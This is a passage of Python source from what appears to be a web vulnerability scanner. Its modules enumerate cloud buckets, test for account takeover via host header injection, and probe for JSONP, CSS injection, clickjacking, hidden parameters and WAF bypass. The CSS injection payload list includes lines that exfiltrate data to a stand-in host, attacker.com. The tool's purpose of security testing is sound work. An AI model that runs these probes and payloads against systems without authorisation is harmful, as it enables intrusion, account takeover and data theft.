                            "description": f"Cloud bucket exists at {ref_url} but returns 403. Bucket enumeration is possible. Data may be exposed through bucket listing if misconfigured.",
                            "recommendation": "Review bucket permissions. Ensure no sensitive bucket names are guessable. Enable access logging.",
                            "url": ref_url,
                            "evidence": f"HTTP 403 from {ref_url} — bucket exists",
                        })
                except Exception: pass
    except Exception: pass

    # Enumerate guessed bucket names
    found_count = 0
    all_patterns = s3_patterns + gcs_patterns + azure_patterns
    for variant in variants[:8]:  # limit to avoid too many requests
        for pattern in all_patterns[:4]:  # check primary patterns
            bucket_url = pattern.format(variant)
            try:
                r = rget(bucket_url, timeout=4, allow_redirects=True)
                _bbody = r.text[:4000]
                # Trust only cloud-storage-native responses (S3/GCS/Azure XML),
                # so a proxy/CDN 403 or unrelated 200 is not reported as a bucket.
                _listing = ("<ListBucketResult" in _bbody or "<EnumerationResults" in _bbody
                            or '"items"' in _bbody and "storage#objects" in _bbody)
                _denied = (("AccessDenied" in _bbody or "<Error" in _bbody or "NoSuchBucket" in _bbody
                            or "InvalidAccessKeyId" in _bbody or "AuthenticationRequired" in _bbody)
                           and ("amazonaws" in _bbody or "googleapis" in _bbody or "<Code>" in _bbody
                                or "windows.net" in _bbody))
                if r.status_code == 200 and _listing:
                    found_count += 1
                    vuln(f"Open cloud bucket: {bucket_url}", "Critical")
                    add("cloud_bucket", {
                        "severity": "Critical",
                        "confirmed": True,
                        "title": f"Open Cloud Storage Bucket: {variant}",
                        "description": f"Cloud storage bucket '{variant}' is publicly readable. All data inside is accessible without credentials.",
                        "recommendation": "Immediately set bucket policy to private. Audit contents for sensitive data. Enable CloudTrail/audit logging.",
                        "url": bucket_url,
                        "evidence": f"HTTP 200 bucket listing from {bucket_url} ({len(r.text)} bytes)",
                    })
                elif r.status_code in (403, 401) and _denied:
                    # Bucket exists but private — still worth noting
                    info(f"Bucket exists (private): {bucket_url}")
                    add("cloud_bucket", {
                        "severity": "Info",
                        "confirmed": True,
                        "title": f"Cloud Bucket Exists (Private): {variant}",
                        "description": f"Bucket '{variant}' exists but is not publicly readable. Verify there are no policy misconfigurations.",
                        "recommendation": "Regularly audit bucket policies. Enable object-level access logging.",
                        "url": bucket_url,
                        "evidence": f"HTTP {r.status_code} (cloud AccessDenied) — bucket exists at {bucket_url}",
                    })
            except Exception: pass

    if found_count == 0:
        good("No open cloud storage buckets found")
    _module_done("cloud_bucket")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 60 — MASS ASSIGNMENT
# ═══════════════════════════════════════════════════════════════════════
def account_takeover_scan(url):
    if _module_skip("acct_takeover"): return
    section("MODULE 61 — ACCOUNT TAKEOVER VECTORS","🔐")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # 1. Password reset endpoint detection
    reset_endpoints = [
        "/forgot-password", "/forgot_password", "/reset-password", "/reset_password",
        "/password/reset", "/password/forgot", "/account/recover",
        "/api/forgot-password", "/api/reset-password", "/auth/reset",
        "/users/password/new", "/account/password/reset",
    ]

    for ep in reset_endpoints:
        try:
            r = rget(base + ep, allow_redirects=True, timeout=TIMEOUT)
            if r.status_code == 200 and len(r.text) > 200:
                body = r.text.lower()
                if any(x in body for x in ["email","forgot","reset","recover","password"]):
                    info(f"Password reset endpoint: {ep}")

                    # Test: host header injection in reset link
                    try:
                        r2 = rpost(base + ep,
                                   data={"email": "attacker@evil.com"},
                                   headers={"Host": "attacker.com", "User-Agent": UA},
                                   timeout=TIMEOUT, allow_redirects=False)
                        if r2.status_code in (200, 302):
                            add("acct_takeover", {
                                "severity": "High",
                                "confirmed": False,
                                "title": f"Password Reset — Host Header Injection Possible",
                                "description": f"Reset endpoint at {base+ep} accepted a POST with forged Host header. If the reset link uses the Host header, attackers can send victims reset links pointing to attacker.com.",
                                "recommendation": "Generate reset links using a configured application URL, never the Host header.",
                                "url": base+ep,
                                "evidence": f"POST to {ep} with Host: attacker.com → {r2.status_code}",
                            })
                    except Exception: pass

                    # Test: email parameter pollution
                    try:
                        r3 = rpost(base + ep,
                                   data={"email": "victim@example.com,attacker@evil.com"},
                                   timeout=TIMEOUT)
                        if r3.status_code == 200:
                            add("acct_takeover", {
                                "severity": "Medium",
                                "confirmed": False,
                                "title": f"Password Reset — Email Parameter Pollution",
                                "description": f"Reset endpoint accepted comma-separated email addresses. If the backend sends to all addresses, attackers who include their email can capture reset tokens.",
                                "recommendation": "Validate that email is a single valid address. Reject comma-separated values.",
                                "url": base+ep,
                                "evidence": f"POST email=victim@example.com,attacker@evil.com → {r3.status_code}",
                            })
                    except Exception: pass

                    # Test: weak reset token (predictable numeric token)
                    # Look for token format in URL/response
                    if "token=" in r.url or "token" in body:
                        add("acct_takeover", {
                            "severity": "Medium",
                            "confirmed": False,
                            "title": f"Password Reset Token Visible in Response",
                            "description": f"The reset endpoint at {base+ep} includes or references a 'token' field. Verify token is cryptographically random (256-bit entropy).",
                            "recommendation": "Use cryptographically secure random tokens (secrets.token_urlsafe(32)). Set short expiry (15 min). Use one-time tokens.",
                            "url": base+ep,
                            "evidence": f"'token' found in reset endpoint body/URL",
                        })
        except Exception: pass

    # 2. Username enumeration on login/reset
    login_ep = None
    for ep in ["/login", "/signin", "/api/login", "/api/auth/login", "/auth"]:
        try:
            r = rget(base + ep, allow_redirects=True, timeout=TIMEOUT)
            if r.status_code == 200:
                login_ep = base + ep
                break
        except Exception: pass

    if login_ep:
        try:
            # Test with known bad user vs known bad password for existing user
            r_nonexist = rpost(login_ep, data={"username": "nonexistentuser123xqz", "password": "wrongpass"}, timeout=TIMEOUT)
            r_mayexist  = rpost(login_ep, data={"username": "admin", "password": "wrongpass"}, timeout=TIMEOUT)

            body1 = r_nonexist.text.lower()
            body2 = r_mayexist.text.lower()

            # Different error messages = username enumeration
            # e.g., "user not found" vs "invalid password"
            user_not_found = any(x in body1 for x in ["user not found","no account","doesn't exist","invalid username"])
            wrong_password = any(x in body2 for x in ["invalid password","wrong password","incorrect password"])

            if user_not_found or wrong_password:
                add("acct_takeover", {
                    "severity": "Medium",
                    "confirmed": True,
                    "title": "Username Enumeration via Login Error Messages",
                    "description": "Login endpoint returns different error messages for non-existent users vs wrong passwords, allowing attackers to enumerate valid usernames.",
                    "recommendation": "Return generic error: 'Invalid username or password' for all failed logins. Use timing-safe comparison.",
                    "url": login_ep,
                    "evidence": f"Non-exist user msg: {body1[:100]} | Wrong pass msg: {body2[:100]}",
                })
            elif r_nonexist.elapsed.total_seconds() - r_mayexist.elapsed.total_seconds() > 1.0:
                add("acct_takeover", {
                    "severity": "Medium",
                    "confirmed": True,
                    "title": "Username Enumeration via Response Timing",
                    "description": f"Login takes {r_mayexist.elapsed.total_seconds():.2f}s for existing users vs {r_nonexist.elapsed.total_seconds():.2f}s for non-existing. Timing difference allows username enumeration.",
                    "recommendation": "Use constant-time comparison for password verification. Add artificial delay to equalize response time.",
                    "url": login_ep,
                    "evidence": f"Timing delta: {abs(r_nonexist.elapsed.total_seconds()-r_mayexist.elapsed.total_seconds()):.2f}s",
                })
        except Exception: pass

    good("Account takeover scan complete")
    _module_done("acct_takeover")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 62 — ReDoS (Regular Expression Denial of Service)
# ═══════════════════════════════════════════════════════════════════════
def clickjacking_scan(url):
    if _module_skip("clickjacking"): return
    section("MODULE 63 — CLICKJACKING","🖱️")

    try:
        r = rget(url, timeout=TIMEOUT)
        hdrs = {k.lower(): v for k,v in r.headers.items()}

        xfo = hdrs.get("x-frame-options","")
        csp = hdrs.get("content-security-policy","")

        frame_protected = False

        if xfo:
            if xfo.upper() in ("DENY","SAMEORIGIN"):
                frame_protected = True
                good(f"X-Frame-Options: {xfo} — Clickjacking protected")
            elif "ALLOW-FROM" in xfo.upper():
                # Allow-from is deprecated and not supported in modern browsers
                frame_protected = False
                add("clickjacking", {
                    "severity": "Medium",
                    "confirmed": True,
                    "title": "X-Frame-Options Uses Deprecated ALLOW-FROM",
                    "description": "X-Frame-Options: ALLOW-FROM is deprecated and not supported by Chrome, Firefox, or Edge. The site may still be frameable in modern browsers.",
                    "recommendation": "Replace X-Frame-Options with the modern CSP frame-ancestors directive.\nNginx: add_header Content-Security-Policy \"frame-ancestors 'none';\" always;\nApache: Header always set Content-Security-Policy \"frame-ancestors 'none'\"\n(Remove any existing X-Frame-Options header to avoid conflicts.)",
                    "url": url,
                    "evidence": f"X-Frame-Options: {xfo}",
                })

        if csp and "frame-ancestors" in csp.lower():
            frame_protected = True
            good(f"CSP frame-ancestors present — Clickjacking protected")

        if not frame_protected:
            # Check if the page can actually be framed (some servers redirect/break in frames)
            vuln(f"Clickjacking — no framing protection on {url}", "Medium")
            add("clickjacking", {
                "severity": "Medium",
                "confirmed": True,
                "title": "Clickjacking Protection Missing",
                "description": "Page lacks X-Frame-Options or Content-Security-Policy frame-ancestors header. Attackers can embed this page in an iframe and trick users into performing unintended actions (clicks, form submissions, purchases).",
                "recommendation": "Protect against Clickjacking — choose one approach:\nOption A (modern): Nginx: add_header Content-Security-Policy \"frame-ancestors 'none';\" always;\nOption B (legacy): Nginx: add_header X-Frame-Options \"DENY\" always;\nApache (modern): Header always set Content-Security-Policy \"frame-ancestors 'none'\"\nApache (legacy): Header always set X-Frame-Options \"DENY\"\nPrefer frame-ancestors; it supersedes X-Frame-Options in all modern browsers.",
                "url": url,
                "evidence": f"X-Frame-Options: {xfo or 'MISSING'} | CSP frame-ancestors: {'MISSING' if 'frame-ancestors' not in csp.lower() else 'present but check value'}",
            })
        else:
            good("Clickjacking protection confirmed")
    except Exception as e:
        info(f"Clickjacking check error: {e}")

    _module_done("clickjacking")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 64 — JSONP INJECTION
# ═══════════════════════════════════════════════════════════════════════
def jsonp_scan(url):
    if _module_skip("jsonp_inject"): return
    section("MODULE 64 — JSONP INJECTION","🔗")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # Common JSONP endpoints
    JSONP_ENDPOINTS = [
        "/api/user", "/api/profile", "/api/data", "/api/account",
        "/jsonp", "/callback", "/api/callback",
        "/api/v1/user", "/api/v2/user",
        "/user.json", "/profile.json", "/data.json",
    ]
    CALLBACK_PARAMS = ["callback", "cb", "jsonp", "jsonpcallback",
                       "jcb", "fn", "func", "function"]
    MALICIOUS_CALLBACK = "alert"

    # Check crawled URLs with query params for JSONP patterns
    to_check = JSONP_ENDPOINTS[:]
    for crawled_url in list(CRAWLED_URLS)[:20]:
        cp = urlparse(crawled_url)
        qp = parse_qs(cp.query)
        if any(cb in qp for cb in CALLBACK_PARAMS):
            to_check.append(cp.path)

    for ep in to_check[:15]:
        ep_url = base + ep
        for cb_param in CALLBACK_PARAMS:
            try:
                test_url = f"{ep_url}?{cb_param}={MALICIOUS_CALLBACK}"
                r = rget(test_url, timeout=TIMEOUT,
                         headers={"Origin": "https://attacker.example.com",
                                  "Referer": "https://attacker.example.com/"})
                ct = r.headers.get("Content-Type","")
                body = r.text

                # JSONP confirmed if: callback name appears in response wrapping JSON
                if MALICIOUS_CALLBACK + "(" in body or MALICIOUS_CALLBACK + " (" in body:
                    vuln(f"JSONP injection CONFIRMED: {ep}?{cb_param}=alert", "High")
                    add("jsonp_inject", {
                        "severity": "High",
                        "confirmed": True,
                        "title": f"JSONP Injection CONFIRMED — {ep}?{cb_param}=",
                        "description": f"CONFIRMED: Endpoint {ep_url} reflects the callback parameter value unvalidated. Attacker can set callback to malicious function name. If authenticated users visit attacker page loading this JSONP, their data is stolen.",
                        "recommendation": "Whitelist allowed callback function names. Prefer CORS over JSONP. Add Content-Type: application/json.",
                        "url": test_url,
                        "evidence": f"Response starts with: {body[:100]}",
                    })
                    break
                elif cb_param in parse_qs(urlparse(r.url).query) and "application/javascript" in ct:
                    add("jsonp_inject", {
                        "severity": "Medium",
                        "confirmed": False,
                        "title": f"Potential JSONP Endpoint — {ep}?{cb_param}=",
                        "description": f"Endpoint returns JavaScript content-type with callback parameter. Manual verification required to confirm JSONP injection.",
                        "recommendation": "Whitelist callback names. Prefer CORS. Set Content-Type: application/json.",
                        "url": test_url,
                        "evidence": f"Content-Type: {ct}",
                    })
            except Exception: pass

    good("JSONP scan complete")
    _module_done("jsonp_inject")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 65 — CSS INJECTION
# ═══════════════════════════════════════════════════════════════════════
def css_injection_scan(url):
    if _module_skip("css_inject"): return
    section("MODULE 65 — CSS INJECTION","🎨")

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        params = {"theme": ["default"], "color": ["blue"],
                  "style": ["light"], "css": [""], "skin": ["default"]}

    CSS_PAYLOADS = [
        "};body{background:red}/*",
        "} body { background-color: red; } /*",
        "@import url('https://attacker.com/steal.css');",
        "* { background: url('http://attacker.com/?d=' attr(data-secret)) }",
        "input[value^='a'] ~ * { background: url('http://attacker.com/a') }",
    ]

    for param in list(params.keys())[:4]:
        for payload in CSS_PAYLOADS[:3]:
            try:
                tp = dict(params); tp[param] = [payload]
                test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
                r = rget(test_url, timeout=TIMEOUT)
                body = r.text
                ct = r.headers.get("Content-Type","")

                # Check if payload appears in CSS context (style block or external CSS)
                if ("text/css" in ct or "<style" in body.lower()) and payload in body:
                    vuln(f"CSS injection CONFIRMED param='{param}'", "Medium")
                    add("css_inject", {
                        "severity": "Medium",
                        "confirmed": True,
                        "title": f"CSS Injection CONFIRMED — Parameter '{param}'",
                        "description": f"CONFIRMED: CSS payload reflected inside <style> block or CSS response. Attackers can inject CSS to exfiltrate CSRF tokens, perform data theft via attribute selectors, or deface the page.",
                        "recommendation": "Sanitize CSS input. Use CSP with strict-dynamic. Never interpolate user input into CSS.",
                        "url": test_url,
                        "evidence": f"Payload '{payload[:50]}' reflected in CSS context",
                    })
                    break
                elif payload in body:
                    add("css_inject", {
                        "severity": "Low",
                        "confirmed": False,
                        "title": f"Potential CSS Injection — Parameter '{param}'",
                        "description": f"CSS payload reflected in HTML response. Manual check required to confirm CSS context.",
                        "recommendation": "Sanitize all user input used in stylesheets or style attributes.",
                        "url": test_url,
                        "evidence": f"Payload '{payload[:50]}' found in response",
                    })
            except Exception: pass

    good("CSS injection scan complete")
    _module_done("css_inject")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 66 — HTTP/2 VULNERABILITIES
# ═══════════════════════════════════════════════════════════════════════
def http2_scan(url):
    if _module_skip("http2_vulns"): return
    section("MODULE 66 — HTTP/2 VULNERABILITIES","🌐")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    try:
        # Check if HTTP/2 is supported
        r = rget(url, timeout=TIMEOUT)
        # requests uses HTTP/1.1 by default; check response version
        # We can detect HTTP/2 support via ALPN/Alt-Svc header
        alt_svc = r.headers.get("Alt-Svc","")
        upgrade = r.headers.get("Upgrade","")
        h2_supported = "h2" in alt_svc or "h2" in upgrade.lower()

        if h2_supported:
            info(f"HTTP/2 advertised via Alt-Svc: {alt_svc}")
            # Note: actual HTTP/2 testing requires httpx or h2 library
            add("http2_vulns", {
                "severity": "Info",
                "confirmed": True,
                "title": "HTTP/2 Protocol Supported",
                "description": f"Server advertises HTTP/2 support via Alt-Svc or Upgrade header. HTTP/2 implementations should be audited for rapid reset (CVE-2023-44487), header injection, and stream ID exhaustion.",
                "recommendation": "Ensure HTTP/2 is current version. Rate-limit streams. Apply server patches for CVE-2023-44487 (Rapid Reset).",
                "url": url,
                "evidence": f"Alt-Svc: {alt_svc}",
            })

        # Check for HTTP/2 Rapid Reset vulnerability indication (CVE-2023-44487)
        # This can't be fully tested without HTTP/2 library but we flag based on version
        server_hdr = r.headers.get("Server","").lower()
        if any(s in server_hdr for s in ["nginx/1.18","nginx/1.19","nginx/1.20","nginx/1.21","nginx/1.22",
                                          "nginx/1.23","nginx/1.24","apache/2.4.5","apache/2.4.56",
                                          "apache/2.4.57","apache/2.4.58"]):
            add("http2_vulns", {
                "severity": "High",
                "confirmed": False,
                "title": f"Potential HTTP/2 Rapid Reset Vulnerability (CVE-2023-44487)",
                "description": f"Server version ({r.headers.get('Server','')}) may be affected by HTTP/2 Rapid Reset DDoS (CVE-2023-44487). This allows attackers to send RST_STREAM immediately after HEADERS to overwhelm server.",
                "recommendation": "Update web server. Apply vendor patches. Implement stream rate limiting. Use DDoS mitigation service.",
                "url": url,
                "evidence": f"Server: {r.headers.get('Server','')}",
            })

        # NOTE: a previous "TE:chunked + CL:5 GET → 200" heuristic was removed —
        # a normal server ignores body-framing headers on a bodyless GET and
        # returns 200, so it flagged every server. Real request-smuggling
        # detection (time-based CL.TE/TE.CL) lives in http_request_smuggling_scan.

    except Exception as e:
        info(f"HTTP/2 scan error: {e}")

    good("HTTP/2 scan complete")
    _module_done("http2_vulns")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 67 — CVE MAPPING (Technology → Known CVEs)
# ═══════════════════════════════════════════════════════════════════════
def cve_mapping_scan(url):
    if _module_skip("cve_scan"): return
    section("MODULE 67 — CVE MAPPING","📋")

    # Pull technology detection results from FINDINGS
    detected_techs = []
    for item in FINDINGS.get("tech", []):
        tech_str = str(item)
        for tech_name in CVE_DB.keys():
            if tech_name.lower() in tech_str.lower():
                detected_techs.append(tech_name)

    # Also check headers directly
    try:
        r = rget(url, timeout=TIMEOUT)
        hdrs_str = str(dict(r.headers)).lower()
        body_low  = r.text[:5000].lower()
        for tech_name in CVE_DB.keys():
            if tech_name.lower() in hdrs_str or tech_name.lower() in body_low:
                if tech_name not in detected_techs:
                    detected_techs.append(tech_name)
    except Exception: pass

    if not detected_techs:
        info("No technologies matched CVE database")
        _module_done("cve_scan"); return

    info(f"CVE mapping: checking {len(detected_techs)} detected technologies")
    mapped_count = 0

    for tech in detected_techs:
        cves = CVE_DB.get(tech, [])
        if cves:
            mapped_count += len(cves)
            # Group by severity
            critical_cves = [c for c in cves if c["cvss"] >= 9.0]
            high_cves     = [c for c in cves if 7.0 <= c["cvss"] < 9.0]

            if critical_cves:
                sev = "Critical"
            elif high_cves:
                sev = "High"
            else:
                sev = "Medium"

            cve_list = ", ".join(c["id"] for c in cves)
            top_cve = max(cves, key=lambda c: c["cvss"])

            vuln(f"CVE match: {tech} → {len(cves)} CVEs (highest: {top_cve['id']} CVSS {top_cve['cvss']})", sev)
            add("cve_scan", {
                "severity": sev,
                "confirmed": False,
                "title": f"CVE Match: {tech} — {len(cves)} Known Vulnerabilities",
                "description": (f"Technology '{tech}' has {len(cves)} known CVEs in database. "
                               f"Highest severity: {top_cve['id']} (CVSS {top_cve['cvss']}): {top_cve['desc']}. "
                               f"ALL CVEs: {cve_list}. "
                               f"Note: Actual exploitability depends on exact version. Verify version before confirming."),
                "recommendation": f"Identify exact {tech} version. Apply all security patches. Subscribe to {tech} security advisories. Consider upgrading to latest stable.",
                "url": url,
                "evidence": f"Technology '{tech}' detected | CVEs: {cve_list}",
            })

    if mapped_count:
        good(f"CVE mapping: {mapped_count} CVEs mapped across {len(detected_techs)} technologies")
    else:
        good("CVE mapping: no known CVEs for detected technologies")

    _module_done("cve_scan")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 68 — S3 BUCKET BRUTE-FORCE
# ═══════════════════════════════════════════════════════════════════════
def s3_brute_scan(url):
    if _module_skip("s3_brute"): return
    section("MODULE 68 — S3 BUCKET BRUTE-FORCE","🪣")

    parsed = urlparse(url)
    domain = parsed.hostname or ""
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — no company name to derive bucket names, skipping")
        _module_done("s3_brute"); return
    parts  = domain.split(".")
    company = re.sub(r"[^a-z0-9-]", "", (parts[-2] if len(parts) >= 2 else parts[0]).lower())

    # Extended bucket name list for brute-force
    BUCKET_NAMES = [
        company, f"{company}-backup", f"{company}-bkp", f"{company}-data",
        f"{company}-files", f"{company}-assets", f"{company}-media",
        f"{company}-uploads", f"{company}-static", f"{company}-images",
        f"{company}-img", f"{company}-logs", f"{company}-log",
        f"{company}-dev", f"{company}-development", f"{company}-staging",
        f"{company}-prod", f"{company}-production", f"{company}-release",
        f"{company}-public", f"{company}-private", f"{company}-storage",
        f"{company}-bucket", f"{company}-store", f"{company}-archive",
        f"{company}-config", f"{company}-conf", f"{company}-secrets",
        f"backup-{company}", f"static-{company}", f"assets-{company}",
        f"files-{company}", f"uploads-{company}", f"media-{company}",
        f"dev-{company}", f"staging-{company}", f"prod-{company}",
        f"{company}backup", f"{company}files", f"{company}data",
        f"{company}2", f"{company}3", f"{company}test",
    ]

    found = 0
    for name in BUCKET_NAMES[:20]:
        for s3_url_tpl in [
            f"https://{name}.s3.amazonaws.com/",
            f"https://s3.amazonaws.com/{name}/",
        ]:
            try:
                r = rget(s3_url_tpl, timeout=4, allow_redirects=True)
                _body = r.text[:4000]
                # Only trust S3-native responses — a proxy/CDN 403 or generic 200
                # must not be mistaken for a real bucket.
                _is_listing = "<ListBucketResult" in _body
                _is_s3_denied = (("AccessDenied" in _body or "<Error" in _body or "NoSuchBucket" in _body)
                                 and ("amazonaws" in _body or "<Code>" in _body or "s3" in r.headers.get("Server", "").lower()))
                if r.status_code == 200 and _is_listing:
                    found += 1
                    files_found = re.findall(r"<Key>([^<]+)</Key>", r.text)
                    vuln(f"Open S3 bucket: {name} ({len(files_found)} objects visible)", "Critical")
                    add("s3_brute", {
                        "severity": "Critical",
                        "confirmed": True,
                        "title": f"Open S3 Bucket Found: {name}",
                        "description": f"S3 bucket '{name}' is publicly readable. {len(files_found)} object(s) visible. Any data stored can be downloaded without authentication.",
                        "recommendation": "Set bucket ACL to private immediately. Add S3 Block Public Access. Audit all objects for sensitive data. Enable CloudTrail.",
                        "url": s3_url_tpl,
                        "evidence": f"HTTP 200 from {s3_url_tpl} | Objects: {', '.join(files_found[:5]) if files_found else 'bucket listing visible'}",
                    })
                    break
                elif r.status_code in (403, 401) and _is_s3_denied:
                    info(f"S3 bucket exists (private): {name}")
                    add("s3_brute", {
                        "severity": "Info",
                        "confirmed": True,
                        "title": f"S3 Bucket Identified (Private): {name}",
                        "description": f"S3 bucket '{name}' exists but access is denied. Verify ACL is intentionally private and no other misconfigurations exist.",
                        "recommendation": "Enable S3 Block Public Access. Use least-privilege IAM policies. Enable access logging.",
                        "url": s3_url_tpl,
                        "evidence": f"HTTP {r.status_code} (S3 AccessDenied) from {s3_url_tpl}",
                    })
                    break
            except Exception: pass

    if found == 0:
        good("No open S3 buckets found in brute-force")
    _module_done("s3_brute")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 69 — WAYBACK MACHINE / ARCHIVE URLS
# ═══════════════════════════════════════════════════════════════════════
def wayback_scan(url):
    if _module_skip("wayback_urls"): return
    section("MODULE 69 — WAYBACK / ARCHIVE URLS","🕰️")

    parsed = urlparse(url)
    domain = parsed.hostname or ""

    try:
        # Query Wayback CDX API for historical URLs
        wb_api = (f"https://web.archive.org/cdx/search/cdx?"
                  f"url={domain}/*&output=json&fl=original&collapse=urlkey"
                  f"&filter=statuscode:200&limit=100")
        r = rget(wb_api, timeout=12, allow_redirects=True)
        if r.status_code == 200:
            try:
                data = r.json()
                # data[0] is header row ["original"], rest are data rows
                if len(data) > 1:
                    historical_urls = [row[0] for row in data[1:] if row]
                    info(f"Wayback: {len(historical_urls)} historical URLs found")

                    # Look for sensitive historical endpoints
                    INTERESTING = [
                        "/admin", "/backup", "/config", "/database", "/db",
                        "/.git", "/.env", "/phpinfo", "/debug", "/test",
                        "/api/", "/swagger", "/actuator", "/console",
                        "/.aws", "/.ssh", "/password", "/secret", "/credential",
                        "/staging", "/dev/", "/internal/", "/private/",
                        ".sql", ".bak", ".zip", ".tar", ".log", ".conf",
                        "?debug=", "?admin=", "?password=", "?token=",
                    ]

                    sensitive_hist = [u for u in historical_urls
                                      if any(x in u.lower() for x in INTERESTING)]

                    if sensitive_hist:
                        warn(f"Wayback: {len(sensitive_hist)} sensitive historical URLs")
                        add("wayback_urls", {
                            "severity": "Medium",
                            "confirmed": True,
                            "title": f"Sensitive Historical URLs in Wayback Machine ({len(sensitive_hist)} URLs)",
                            "description": f"Wayback Machine has {len(historical_urls)} archived URLs for {domain}. {len(sensitive_hist)} appear sensitive. Historical endpoints may still be accessible or reveal application structure.",
                            "recommendation": "Test each sensitive historical URL for current accessibility. Remove sensitive files from production. Add to robots.txt (note: doesn't remove existing archives).",
                            "url": url,
                            "evidence": "Sensitive URLs: " + " | ".join(sensitive_hist[:5]),
                        })

                        # Try to access top 5 sensitive historical URLs
                        for hist_url in sensitive_hist[:5]:
                            try:
                                r2 = rget(hist_url, timeout=5, allow_redirects=True)
                                if r2.status_code == 200 and len(r2.text) > 100:
                                    vuln(f"Historical endpoint still live: {hist_url}", "High")
                                    add("wayback_urls", {
                                        "severity": "High",
                                        "confirmed": True,
                                        "title": f"Historical Sensitive Endpoint Still Accessible: {hist_url[:80]}",
                                        "description": f"CONFIRMED: Historical URL from Wayback Machine is still live and returns 200. This endpoint may contain sensitive information or deprecated functionality.",
                                        "recommendation": "Remove or restrict access to this endpoint. Conduct full security audit of this path.",
                                        "url": hist_url,
                                        "evidence": f"HTTP 200, {len(r2.text)} bytes — URL from Wayback archive is still live",
                                    })
                            except Exception: pass
                    else:
                        info(f"Wayback: {len(historical_urls)} URLs found, none appear sensitive")
                        add("wayback_urls", {
                            "severity": "Info",
                            "confirmed": True,
                            "title": f"Wayback Machine: {len(historical_urls)} Historical URLs Archived",
                            "description": f"Wayback Machine has archived {len(historical_urls)} URLs for {domain}. No obviously sensitive paths detected.",
                            "recommendation": "Periodically review archived URLs. Remove sensitive content from production.",
                            "url": url,
                            "evidence": f"{len(historical_urls)} historical URLs found",
                        })
                else:
                    info(f"Wayback: no historical data for {domain}")
            except (ValueError, KeyError): pass
        else:
            info(f"Wayback CDX API returned HTTP {r.status_code}")
    except Exception as e:
        info(f"Wayback scan error: {e}")

    good("Wayback scan complete")
    _module_done("wayback_urls")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 70 — PARAMETER DISCOVERY (Arjun-style)
# ═══════════════════════════════════════════════════════════════════════
def param_discovery_scan(url):
    if _module_skip("param_discover"): return
    section("MODULE 70 — PARAMETER DISCOVERY","🔎")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    path   = parsed.path or "/"

    # Common hidden parameters to test
    HIDDEN_PARAMS = [
        "id", "user_id", "uid", "account", "admin", "debug", "test",
        "redirect", "url", "next", "return", "callback", "file", "path",
        "include", "require", "page", "module", "action", "cmd", "command",
        "exec", "execute", "query", "search", "q", "s", "token", "key",
        "api_key", "apikey", "secret", "password", "pass", "pwd",
        "email", "username", "user", "name", "type", "format", "output",
        "lang", "language", "locale", "currency", "country",
        "category", "cat", "section", "sub", "parent",
        "sort", "order", "orderby", "dir", "asc", "desc",
        "limit", "offset", "count", "size", "num",
        "start", "end", "from", "to", "date",
        "tab", "view", "mode", "layout", "theme", "color",
        "source", "ref", "referrer", "origin",
        "verbose", "log", "trace", "data", "value",
        "config", "conf", "setting", "options",
        "auth", "access", "role", "permission",
        "proxy", "host", "server", "port", "ip",
        "xml", "json", "yaml", "content", "body",
    ]

    # Baseline response for comparison
    try:
        r_baseline = rget(url, timeout=TIMEOUT)
        baseline_len = len(r_baseline.text)
        baseline_status = r_baseline.status_code
    except Exception:
        good("Parameter discovery skipped — baseline failed")
        _module_done("param_discover"); return

    info(f"Parameter discovery: testing {len(HIDDEN_PARAMS)} parameters on {path}")
    discovered = []

    def _test_param(param):
        try:
            test_url = f"{base}{path}?{param}=test"
            r = rget(test_url, timeout=TIMEOUT, allow_redirects=True)
            # Different status = interesting
            if r.status_code != baseline_status:
                discovered.append((param, r.status_code, f"Status changed: {baseline_status} → {r.status_code}"))
                return
            # Significantly different response size = interesting
            diff = abs(len(r.text) - baseline_len)
            if diff > 500:  # > 500 bytes difference
                discovered.append((param, r.status_code, f"Response size changed: {baseline_len} → {len(r.text)} bytes (Δ {diff})"))
                return
            # Error indicators = interesting
            body_low = r.text.lower()
            if any(x in body_low for x in ["undefined","null","notice:","warning:","error:"]):
                # Also check if NOT in baseline
                if not any(x in r_baseline.text.lower() for x in ["undefined","null","notice:","warning:","error:"]):
                    discovered.append((param, r.status_code, "Error indicator appeared in response"))
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=20) as ex:
        futs = [ex.submit(_test_param, p) for p in HIDDEN_PARAMS]
        for f in as_completed(futs): _pass(f)

    if discovered:
        warn(f"Parameter discovery: {len(discovered)} hidden parameters found")
        for param, status, reason in discovered[:10]:
            add("param_discover", {
                "severity": "Medium",
                "confirmed": False,
                "title": f"Hidden Parameter Discovered: '{param}'",
                "description": f"Parameter '{param}' produced a different server response than the baseline. This suggests the parameter is processed by the application. Manual testing required to determine exploitability.",
                "recommendation": "Review all discovered parameters for injection vulnerabilities (SQLi, XSS, SSRF, path traversal). Remove unnecessary debug/admin parameters from production.",
                "url": f"{base}{path}?{param}=test",
                "evidence": f"Param '{param}' → {reason}",
            })
    else:
        good("No hidden parameters discovered")

    _module_done("param_discover")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 71 — RACE CONDITION TESTING
# ═══════════════════════════════════════════════════════════════════════
def waf_bypass_scan(url):
    """Test WAF bypass techniques — if WAF detected, try to find bypasses."""
    if _module_skip("waf_bypass"): return
    # Only run if WAF was detected
    waf_detected = any(item.get("title","").startswith("WAF") for item in FINDINGS.get("waf",[])) if FINDINGS.get("waf") else False

    if not waf_detected:
        info("No WAF detected — skipping WAF bypass scan")
        _module_done("waf_bypass"); return

    section("WAF BYPASS TESTING","🛡️")

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        params = {"id": ["1"], "search": ["test"]}

